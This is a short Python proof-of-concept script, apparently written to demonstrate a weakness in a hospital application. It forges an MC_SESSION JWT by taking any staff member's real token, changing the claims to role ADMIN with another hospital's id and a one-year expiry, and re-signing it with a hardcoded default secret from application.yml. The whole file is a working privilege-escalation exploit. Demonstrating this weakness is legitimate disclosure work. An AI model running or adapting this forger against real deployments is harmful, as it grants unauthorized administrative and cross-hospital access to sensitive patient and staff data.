#!/usr/bin/env python3
"""Shows what the public default JWT secret allows: takes a real session token (any staff member's), keeps its
user id, and re-signs it with role ADMIN and another hospital's id using the default secret from application.yml.
Works on any server started without JWT_SECRET (the default in application.yml, and the root docker-compose.yml default).
  python3 -I forge_jwt.py <cookie-jar> <hospital-id> [secret]  -> prints a forged MC_SESSION value"""
import base64, hashlib, hmac, json, sys, time
jar, hid = sys.argv[1], sys.argv[2]
secret = sys.argv[3] if len(sys.argv) > 3 else "local-dev-only-secret-change-me-0123456789abcdef"
tok = [l.split("\t")[6].strip() for l in open(jar) if "\tMC_SESSION\t" in l][0]
b64 = lambda b: base64.urlsafe_b64encode(b).rstrip(b"=").decode()
pad = lambda s: s + "=" * (-len(s) % 4)
claims = json.loads(base64.urlsafe_b64decode(pad(tok.split(".")[1])))
claims.update({"role": "ADMIN", "hid": hid, "name": "Forged", "iat": int(time.time()), "exp": int(time.time()) + 3600 * 24 * 365})
head = b64(json.dumps({"alg": "HS256"}).encode()) + "." + b64(json.dumps(claims).encode())
print(head + "." + b64(hmac.new(secret.encode(), head.encode(), hashlib.sha256).digest()))
